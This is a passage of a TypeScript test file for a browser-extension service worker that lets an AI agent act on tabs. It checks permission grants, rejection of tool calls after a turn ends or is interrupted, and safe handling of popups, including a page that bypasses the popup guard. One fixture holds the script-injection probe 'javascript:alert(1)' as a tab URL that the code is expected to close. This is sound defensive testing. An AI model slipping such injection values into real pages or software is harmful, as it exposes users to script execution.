    permissionGranted = false;
    await expect(serviceWorkerTestHooks.routeRequest({
      type: "CHAT_SEND",
      requestId: requestId(),
      threadId: "thread-2",
      clientMessageId: requestId(),
      text: "Inspect mail",
    })).resolves.toEqual({ turnId: "turn-2" });
    await serviceWorkerTestHooks.handleDynamicToolCall({
      ...inspectCall,
      requestId: 12,
      threadId: "thread-2",
      turnId: "turn-2",
      callId: "call-closed-permission",
      arguments: { idempotencyKey: "inspect-00000002" },
    });
    tabs.delete(99);
    permissionGranted = true;
    await expect(serviceWorkerTestHooks.routeRequest({
      type: "PAGE_CONTROL_PERMISSION_RESULT",
      requestId: requestId(),
      callId: "call-closed-permission",
      originPattern: "https://mail.google.com/*",
      granted: true,
    })).rejects.toThrow(/No tab/i);
    expect(nativeRequests).toContainEqual(expect.objectContaining({
      method: "tool.respond",
      params: expect.objectContaining({ success: false }),
    }));

    await serviceWorkerTestHooks.finishBrowserTurn("turn-1");
    expect(indicatorStates.at(-1)).toEqual({ tabId: 12, active: false });
    const queryCount = query.mock.calls.length;
    await serviceWorkerTestHooks.handleDynamicToolCall({
      requestId: 11,
      threadId: "thread-1",
      turnId: "turn-1",
      callId: "call-late",
      namespace: "tabs",
      tool: "list",
      arguments: {},
    });
    expect(query).toHaveBeenCalledTimes(queryCount);
    expect(nativeRequests).toContainEqual(expect.objectContaining({
      method: "tool.respond",
      params: expect.objectContaining({ success: false }),
    }));

    visibleTabId = 12;
    localData.codexSidebarTaskControlOrigins = [];
    localData.codexSidebarFullAccessHostGrant = true;
    const indicatorCount = indicatorStates.length;
    await expect(serviceWorkerTestHooks.routeRequest({
      type: "CHAT_SEND",
      requestId: requestId(),
      threadId: "thread-3",
      clientMessageId: requestId(),
      text: "Check my calendar again at https://calendar.google.com/calendar/day.",
    })).resolves.toEqual({ turnId: "turn-3" });
    expect(indicatorStates).toHaveLength(indicatorCount);
    await serviceWorkerTestHooks.handleDynamicToolCall({
      ...inspectCall,
      requestId: 14,
      threadId: "thread-3",
      turnId: "turn-3",
      callId: "call-inspect-again",
      arguments: { idempotencyKey: "inspect-00000003" },
    });
    expect(indicatorStates.at(-1)).toEqual({ tabId: 12, active: true });
    await expect(serviceWorkerTestHooks.routeRequest({
      type: "BROWSER_STATE_READ",
      requestId: requestId(),
    })).resolves.toMatchObject({
      prompts: expect.not.arrayContaining([
        expect.objectContaining({ data: expect.objectContaining({ callId: "call-inspect-again" }) }),
      ]),
    });
    await serviceWorkerTestHooks.handleDynamicToolCall({
      requestId: 15,
      threadId: "thread-3",
      turnId: "turn-3",
      callId: "call-open-calendar",
      namespace: "tabs",
      tool: "open",
      arguments: { url: "https://calendar.google.com/calendar/day" },
    });
    expect(indicatorStates.slice(-2)).toEqual([
      { tabId: 12, active: false },
      { tabId: 77, active: true },
    ]);
    const inspectOpened = { ...inspectCall, requestId: 16, threadId: "thread-3", turnId: "turn-3", callId: "inspect-opened" };
    const inspectionCount = () => sendMessage.mock.calls.filter(([tabId, command]) => tabId === 77 && command.action === "INSPECT").length;
    await serviceWorkerTestHooks.handleDynamicToolCall(inspectOpened);
    await serviceWorkerTestHooks.handleDynamicToolCall({ ...inspectOpened, requestId: 17 });
    expect(inspectionCount()).toBe(1);
    await serviceWorkerTestHooks.handleDynamicToolCall({ ...inspectOpened, requestId: 18, callId: "inspect-opened-again" });
    expect(inspectionCount()).toBe(2);
    await serviceWorkerTestHooks.handleDynamicToolCall({ ...inspectOpened, requestId: 19, callId: "inspect-wrong-tab", arguments: { tabId: 12 } });
    expect(inspectionCount()).toBe(2);
    expect(nativeRequests).toContainEqual(expect.objectContaining({
      method: "tool.respond",
      params: { requestId: 19, success: false, result: { error: expect.stringContaining("Retry with {}") } },
    }));
    await serviceWorkerTestHooks.routeRequest({
      type: "CHAT_INTERRUPT",
      requestId: requestId(),
      threadId: "thread-3",
      turnId: "turn-3",
    });
    expect(indicatorStates.at(-1)).toEqual({ tabId: 77, active: false });
    expect(nativeRequests.filter(request => request.method === "chat.interrupt")).toEqual([
      expect.objectContaining({ params: { threadId: "thread-3", turnId: "turn-3" } }),
    ]);
    const queriesAtStop = query.mock.calls.length;
    await serviceWorkerTestHooks.handleDynamicToolCall({
      requestId: 16, threadId: "thread-3", turnId: "turn-3", callId: "late-after-stop", namespace: "tabs", tool: "list", arguments: {},
    });
    expect(query).toHaveBeenCalledTimes(queriesAtStop);
    expect(nativeRequests).toContainEqual(expect.objectContaining({ method: "tool.respond", params: expect.objectContaining({ requestId: 16, success: false }) }));

    removedListener?.(12);
    await new Promise((resolve) => setTimeout(resolve, 0));
    await expect(serviceWorkerTestHooks.getThreadWorkingTab("thread-1")).resolves.toBeUndefined();

  });

  it("does not retarget the task to a popup when the click fails", async () => {
    const sessionData: Record<string, unknown> = {};
    const localData: Record<string, unknown> = {};
    const create = vi.fn(async (properties: chrome.tabs.CreateProperties) => ({
      id: 77,
      windowId: properties.windowId ?? 1,
      url: properties.url,
      title: "Deferred workspace",
      active: properties.active ?? true,
    }));
    vi.stubGlobal("chrome", {
      runtime: {
        id: "extension-id",
        sendMessage: vi.fn(async () => undefined),
        onMessage: { addListener: vi.fn() },
        onInstalled: { addListener: vi.fn() },
        onStartup: { addListener: vi.fn() },
      },
      storage: { session: storageArea(sessionData), local: storageArea(localData) },
      tabs: {
        get: vi.fn(async (tabId: number) => {
          if (tabId === 12) throw new Error("No tab with id");
          return { id: 77, windowId: 1, url: "https://example.com/deferred-workspace" };
        }),
        create,
        onRemoved: { addListener: vi.fn() },
      },
      sidePanel: { setPanelBehavior: vi.fn(async () => undefined) },
    });

    const { serviceWorkerTestHooks } = await import("../src/background/service-worker");
    const result = await serviceWorkerTestHooks.processCapturedPopup({
      requestId: 13,
      threadId: "thread-popup",
      turnId: "turn-popup",
      callId: "call-popup",
      namespace: "page",
      tool: "click",
      arguments: {
        idempotencyKey: "click-popup-00001",
        ref: { id: "e1", snapshotId: "snapshot-popup", tabId: 12, origin: "https://calendar.google.com" },
      },
    }, {
      key: "thread-popup:turn-popup",
      threadId: "thread-popup",
      turnId: "turn-popup",
      actionCount: 0,
      canceled: false,
      authorizedTabId: 12,
      updatedAt: Date.now(),
    }, {
      clicked: false,
      actionError: "Executor response failed after dispatch.",
      popupAttempts: 1,
      popupUrls: ["https://example.com/deferred-workspace"],
    });

    expect(create).not.toHaveBeenCalled();
    expect(result).toEqual({
      clicked: false,
      actionError: "Executor response failed after dispatch.",
      popupAttempts: 1,
      popupUrls: ["https://example.com/deferred-workspace"],
    });
    expect(serviceWorkerTestHooks.actionResultFailed(result)).toBe(true);
    expect(serviceWorkerTestHooks.actionResultFailed({ clicked: true })).toBe(false);
    await expect(serviceWorkerTestHooks.getThreadWorkingTab("thread-popup")).resolves.toBeUndefined();
  });

  it("opens a page-chosen popup URL only in the background and without inheriting page access", async () => {
    const sessionData: Record<string, unknown> = {};
    const localData: Record<string, unknown> = {};
    const create = vi.fn(async (properties: chrome.tabs.CreateProperties) => ({
      id: 77,
      windowId: properties.windowId ?? 1,
      url: properties.url,
      title: "Deferred workspace",
      active: properties.active ?? true,
    }));
    vi.stubGlobal("chrome", {
      runtime: {
        id: "extension-id",
        sendMessage: vi.fn(async () => undefined),
        onMessage: { addListener: vi.fn() },
        onInstalled: { addListener: vi.fn() },
        onStartup: { addListener: vi.fn() },
      },
      storage: { session: storageArea(sessionData), local: storageArea(localData) },
      tabs: {
        get: vi.fn(async (tabId: number) => {
          if (tabId === 12) throw new Error("No tab with id");
          return { id: 77, windowId: 1, url: "https://example.com/deferred-workspace" };
        }),
        create,
        onRemoved: { addListener: vi.fn() },
      },
      sidePanel: { setPanelBehavior: vi.fn(async () => undefined) },
    });

    const { serviceWorkerTestHooks } = await import("../src/background/service-worker");
    let task: Parameters<typeof serviceWorkerTestHooks.processCapturedPopup>[1];
    const result = await serviceWorkerTestHooks.processCapturedPopup({
      requestId: 13,
      threadId: "thread-popup",
      turnId: "turn-popup",
      callId: "call-popup",
      namespace: "page",
      tool: "click",
      arguments: {
        idempotencyKey: "click-popup-00001",
        ref: { id: "e1", snapshotId: "snapshot-popup", tabId: 12, origin: "https://calendar.google.com" },
      },
    }, task = {
      key: "thread-popup:turn-popup",
      threadId: "thread-popup",
      turnId: "turn-popup",
      actionCount: 0,
      canceled: false,
      authorizedTabId: 12,
      updatedAt: Date.now(),
    }, {
      clicked: true,
      popupAttempts: 1,
      popupUrls: ["https://example.com/deferred-workspace"],
    });

    expect(create).toHaveBeenCalledWith({
      url: "https://example.com/deferred-workspace",
      active: false,
    });
    expect(result).toEqual(expect.objectContaining({
      openedPopupTabId: 77,
      openedInBackground: true,
    }));
    expect(task.authorizedTabId).toBe(77);
    expect(task.authorizedOrigin).toBeUndefined();
    await expect(serviceWorkerTestHooks.getThreadWorkingTab("thread-popup")).resolves.toBe(77);
  });

  it("reuses a tab created when the page bypasses the popup guard", async () => {
    const sessionData: Record<string, unknown> = {};
    const localData: Record<string, unknown> = {};
    const create = vi.fn();
    const update = vi.fn(async () => ({ id: 88, active: false }));
    const remove = vi.fn(async () => undefined);
    vi.stubGlobal("chrome", {
      runtime: {
        id: "extension-id",
        sendMessage: vi.fn(async () => undefined),
        onMessage: { addListener: vi.fn() },
        onInstalled: { addListener: vi.fn() },
        onStartup: { addListener: vi.fn() },
      },
      storage: { session: storageArea(sessionData), local: storageArea(localData) },
      tabs: {
        get: vi.fn(async (tabId: number) => tabId === 12
          ? { id: 12, windowId: 1, url: "https://example.com" }
          : { id: tabId, windowId: 1, url: "", pendingUrl: tabId === 91 ? "https://example.com/late" : undefined }),
        create,
        update,
        remove,
        onRemoved: { addListener: vi.fn() },
      },
      sidePanel: { setPanelBehavior: vi.fn(async () => undefined) },
    });

    const { serviceWorkerTestHooks } = await import("../src/background/service-worker");
    const result = await serviceWorkerTestHooks.processCapturedPopup({
      requestId: 14,
      threadId: "thread-bypass",
      turnId: "turn-bypass",
      callId: "call-bypass",
      namespace: "page",
      tool: "click",
      arguments: {
        idempotencyKey: "click-bypass-00001",
        ref: { id: "e1", snapshotId: "snapshot-bypass", tabId: 12, origin: "https://example.com" },
      },
    }, {
      key: "thread-bypass:turn-bypass",
      threadId: "thread-bypass",
      turnId: "turn-bypass",
      actionCount: 0,
      canceled: false,
      authorizedTabId: 12,
      updatedAt: Date.now(),
    }, {
      clicked: true,
      popupAttempts: 0,
      popupUrls: [],
      createdTabs: [
        { id: 88, url: "https://example.com/workspace", active: true },
        { id: 89, url: "javascript:alert(1)" },
        { id: 90, url: "" },
      ],
    });

    expect(create).not.toHaveBeenCalled();
    expect(update).toHaveBeenCalledWith(88, { active: false });
    expect(remove).toHaveBeenCalledWith(89);
    expect(remove).toHaveBeenCalledWith(90);
    expect(result).toEqual(expect.objectContaining({
      openedPopupTabId: 88,
      openedPopupUrl: "https://example.com/workspace",
      openedInBackground: true,
    }));
  });

  it("adopts a popup tab whose address arrives after the click", async () => {
    const sessionData: Record<string, unknown> = {};
    const localData: Record<string, unknown> = {};
    const create = vi.fn();
    const update = vi.fn(async () => ({ id: 88, active: false }));
    const remove = vi.fn(async () => undefined);
    vi.stubGlobal("chrome", {
      runtime: {
        id: "extension-id",
        sendMessage: vi.fn(async () => undefined),
        onMessage: { addListener: vi.fn() },
        onInstalled: { addListener: vi.fn() },
        onStartup: { addListener: vi.fn() },
      },
      storage: { session: storageArea(sessionData), local: storageArea(localData) },
      tabs: {
        get: vi.fn(async (tabId: number) => tabId === 12
          ? { id: 12, windowId: 1, url: "https://example.com" }
          : { id: tabId, windowId: 1, url: "", pendingUrl: tabId === 91 ? "https://example.com/late" : undefined }),
        create,
        update,
        remove,
        onRemoved: { addListener: vi.fn() },
      },
      sidePanel: { setPanelBehavior: vi.fn(async () => undefined) },
    });

    const { serviceWorkerTestHooks } = await import("../src/background/service-worker");
    const result = await serviceWorkerTestHooks.processCapturedPopup({
      requestId: 14,
      threadId: "thread-bypass",
      turnId: "turn-bypass",
      callId: "call-bypass",
      namespace: "page",
      tool: "click",
      arguments: {
        idempotencyKey: "click-bypass-00001",
        ref: { id: "e1", snapshotId: "snapshot-bypass", tabId: 12, origin: "https://example.com" },
      },
    }, {
      key: "thread-bypass:turn-bypass",
      threadId: "thread-bypass",
      turnId: "turn-bypass",
      actionCount: 0,
      canceled: false,
      authorizedTabId: 12,
      updatedAt: Date.now(),
    }, {
      clicked: true,
      popupAttempts: 0,
      popupUrls: [],
      createdTabs: [{ id: 91, url: "", active: false }],
    });

    expect(create).not.toHaveBeenCalled();
    expect(remove).not.toHaveBeenCalled();
    expect(result).toEqual(expect.objectContaining({
      openedPopupTabId: 91,
      openedPopupUrl: "https://example.com/late",
      openedInBackground: true,
    }));
  });

  it("refuses recording during a browser task and refuses chat while recording", async () => {
    const sessionData: Record<string, unknown> = {
      codexSidebarBrowserTasks: [{
        key: "thread-1:turn-1",
        threadId: "thread-1",
        turnId: "turn-1",
        actionCount: 0,
        canceled: false,
        updatedAt: Date.now(),
      }],
    };
    const localData: Record<string, unknown> = {};
    const tabs = new Map<number, chrome.tabs.Tab>([[12, {
      id: 12,
      windowId: 1,
      index: 0,
      active: true,
      pinned: false,
      highlighted: false,
      incognito: false,
      selected: false,
      discarded: false,
      autoDiscardable: true,
      frozen: false,
      lastAccessed: Date.now(),
      groupId: -1,
      title: "Example",
      url: "https://example.com/start",
      status: "complete",
    } as chrome.tabs.Tab]]);
    let nativeMessageListener: ((message: unknown) => void) | undefined;
    const port = {
      onMessage: { addListener: (listener: (message: unknown) => void) => { nativeMessageListener = listener; } },
      onDisconnect: { addListener: vi.fn() },
      postMessage: (message: NativeRequest) => {
        queueMicrotask(() => nativeMessageListener?.({
          type: "response",
          id: message.id,
          ok: true,
          data: message.method === "chat.send" ? { turnId: "turn-2" } : {},
        }));
      },
    };
    vi.stubGlobal("chrome", {
      runtime: {
        id: "extension-id",
        connectNative: () => port,
        sendMessage: vi.fn(async () => undefined),
        onMessage: { addListener: vi.fn() },
        onConnect: { addListener: vi.fn() },
        onInstalled: { addListener: vi.fn() },
        onStartup: { addListener: vi.fn() },
      },
      storage: { session: storageArea(sessionData), local: storageArea(localData) },
      tabs: {
        query: vi.fn(async () => [tabs.get(12)]),
        get: vi.fn(async (tabId: number) => {
          const tab = tabs.get(tabId);
          if (!tab) throw new Error("missing tab");
          return tab;
        }),
        sendMessage: vi.fn(async () => ({ ok: true, data: {} })),
        onRemoved: { addListener: vi.fn() },
        onActivated: { addListener: vi.fn() },
        onUpdated: { addListener: vi.fn() },
      },
      permissions: { contains: vi.fn(async () => false) },
      scripting: { executeScript: vi.fn(async () => []) },
      sidePanel: { setPanelBehavior: vi.fn(async () => undefined) },
    });

    const { serviceWorkerTestHooks } = await import("../src/background/service-worker");
    const requestId = () => crypto.randomUUID();
    await expect(serviceWorkerTestHooks.routeRequest({
      type: "RECORDING_START",
      requestId: requestId(),
      description: "Do the example task from the current request.",
    })).rejects.toThrow(/browser task/i);

    sessionData.codexSidebarBrowserTasks = [];
    const started = await serviceWorkerTestHooks.routeRequest({
      type: "RECORDING_START",
      requestId: requestId(),
      description: "Do the example task from the current request.",
    }) as { status: string; pendingOrigin: string };
    expect(started.status).toBe("needs-permission");
    expect(started.pendingOrigin).toBe("https://example.com");
    await expect(serviceWorkerTestHooks.getThreadWorkingTab("thread-record")).resolves.toBeUndefined();
    await expect(serviceWorkerTestHooks.routeRequest({
      type: "CHAT_SEND",
      requestId: requestId(),
      threadId: "thread-record",
      clientMessageId: requestId(),
      text: "hello",
    })).rejects.toThrow(/skill recording/i);

    await serviceWorkerTestHooks.routeRequest({ type: "RECORDING_CANCEL", requestId: requestId() });
    await expect(serviceWorkerTestHooks.routeRequest({
      type: "CHAT_SEND",
      requestId: requestId(),
      threadId: "thread-record",
      clientMessageId: requestId(),
      text: "hello",
    })).resolves.toEqual({ turnId: "turn-2" });
  });
});
